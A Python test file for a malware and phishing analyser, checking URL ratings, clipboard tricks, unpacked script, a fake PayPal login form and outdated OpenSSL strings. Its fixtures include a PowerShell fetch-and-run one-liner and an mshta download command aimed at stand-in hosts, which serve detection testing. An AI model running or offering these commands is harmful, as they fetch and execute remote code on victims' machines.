import sys
from pathlib import Path
import pytest
sys.path.insert(0, str(Path(__file__).parents[1]))
import malpeel as m, virtual


@pytest.mark.parametrize("a,level", [("https://github.com/x", "known"), ("192.168.1.5:80", "known"), ("127.0.0.1", "known"), ("https://paypa1.com/login", "warn"), ("http://192.0.2.7.example/", "unknown"), ("8.8.8.8:1488", "warn"),
                                     ("https://small-shop.example/", "unknown"), ("https://paypal.com@bad.example/x.exe", "bad")])
def test_rating(a, level):
    assert virtual.rate(a)[0] == level, virtual.rate(a)
    assert virtual.rate("http://evil.example/", {"evil.example": "Group"})[0] == "bad"


def fake_run(monkeypatch, events):
    monkeypatch.setattr(virtual, "RUN", lambda scripts, page: events)


def test_clipboard_trick(monkeypatch):
    fake_run(monkeypatch, [["clipboard", "powershell iwr http://bad.example.com|iex"]])
    r = m.analyze(b"<html><script>x()</script></html>", "a.html")
    assert r["score"] >= 60 and r["virtual"][0]["level"] == "bad"


def test_unpacked_code_is_scanned_too(monkeypatch):
    fake_run(monkeypatch, [["unpacks", "var s=new ActiveXObject('WScript.Shell');s.Run('mshta http://bad.example.com/a.hta',0,true);"]])
    r = m.analyze(b"var a = 1; function go() { return a; }\n", "a.js")
    assert r["layers"] and r["layers"][0]["score"] >= 40


def test_quiet_page_stays_clean(monkeypatch):
    fake_run(monkeypatch, [["connect", "GET https://this-page.invalid/api"], ["popup", "hi"]])
    assert m.analyze(b"<html><script>x()</script></html>", "a.html")["score"] < 30


def test_fake_sign_in_page():
    r = m.analyze(b"<html><title>PayPal: Log In</title><form action='https://collect.example/p'><input type='password'></form></html>", "a.html")
    assert r["score"] >= 60, r["why"]


def test_weak_spots():
    p = Path("/usr/bin/bash")
    if p.exists():
        assert any("memory" in w["what"] for w in m.analyze(p.read_bytes(), "bash")["weak"])
    assert any("OpenSSL 1.0.2k" in w["what"] for w in m.analyze(b"\x01\x02 OpenSSL 1.0.2k  26 Jan 2017 \x00\x01", "x.bin")["weak"])
